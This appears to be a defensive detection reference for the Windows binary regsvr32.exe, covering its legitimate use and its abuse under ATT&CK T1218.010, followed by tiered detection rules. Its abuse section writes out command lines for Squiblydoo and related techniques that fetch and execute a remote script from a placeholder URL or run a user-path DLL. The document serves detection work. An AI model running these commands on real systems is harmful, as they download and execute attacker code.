# regsvr32.exe

**Binary:** `C:\Windows\System32\regsvr32.exe`, `C:\Windows\SysWOW64\regsvr32.exe`
**BSM prefix:** RSV
**ATT&CK:** T1218.010

## Intended Purpose

Regsvr32 registers and unregisters OLE controls including DLLs and ActiveX controls in the Windows registry. It is invoked by software installers to register COM components (`regsvr32 component.dll`) and by uninstallers to remove them (`regsvr32 /u component.dll`). In legitimate operation, regsvr32 loads a DLL from a system-trusted path, calls its `DllRegisterServer` or `DllUnregisterServer` export, and exits. It does not produce file output or spawn child processes.

*Reference: [Microsoft Docs — regsvr32](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/regsvr32)*

## Abuse Surface

1. **Squiblydoo** — `regsvr32 /s /n /u /i:http://{URL}/payload.sct scrobj.dll`. Loads the Windows Script Component runtime (scrobj.dll) and directs it to fetch and execute a remote SCT file containing JScript or VBScript. T1218.010.

2. **Remote SCT execution** — `regsvr32 /i:http://{URL}/payload.sct scrobj.dll`. Variant of Squiblydoo without the silent/unregister flags. T1218.010.

3. **DLL proxy execution** — `regsvr32 {user-path}\malicious.dll`. Registers a DLL from a user-writable path, executing its DllRegisterServer function. T1218.010.

*Reference: [LOLBAS — Regsvr32](https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/), [ATT&CK T1218.010](https://attack.mitre.org/techniques/T1218/010/)*

## Behavioral Contrast

Legitimate regsvr32 loads DLLs from system-trusted or application directories. The divergences: scrobj.dll is never loaded during standard COM registration; remote SCT URLs never appear in legitimate invocations; DLLs from staging paths indicate attacker-supplied components rather than application installations.

## BSM Detections

### BN — Benign

**RSV-BN1** — System DLL registration. The DLL is from a system-trusted path, no scrobj.dll or remote SCT reference, no user-path DLL indicator.

### SUS — Suspicious

**RSV-SUS1** — DLL from a user-writable path (`CmdHasUserPathDll`). The DLL being registered is outside system-trusted directories. Ambiguous alone because application installers may register DLLs from installation-staging directories.

### OOB — OutOfBound

**RSV-OOB1** — scrobj.dll reference (`CmdHasScrobj`). The command line references the Windows Script Component runtime. This is the Squiblydoo technique. No legitimate COM registration workflow loads scrobj.dll via regsvr32. Zero-FP signal.

**RSV-OOB2** — Remote SCT URL (`CmdHasRemoteSct`). The `/i:` parameter contains an HTTP/HTTPS URL. Regsvr32 is being directed to fetch and execute a remote script component. No legitimate regsvr32 operation references remote URLs. Zero-FP signal.

**RSV-OOB3** — User-path DLL AND executable output. Convergence of RSV-SUS1 with `HasExecutableOutput`. An untrusted DLL registration produced executable file output, indicating the DLL's registration function is being abused to stage payloads.

**RSV-OOB4** — User-path DLL AND LOLBin child. Convergence of RSV-SUS1 with `HasLolbinChild`. An untrusted DLL registration spawned a LOLBin child process, indicating the DLL's code is acting as an execution proxy.

### CAC — ConfirmedAttackChain

**RSV-CAC1** — LOLBin child AND one of: scrobj.dll, remote SCT, or user-path DLL with executable output. A known proxy-execution indicator (Squiblydoo, remote SCT, or user-path execution) combined with chain propagation to another LOLBin.
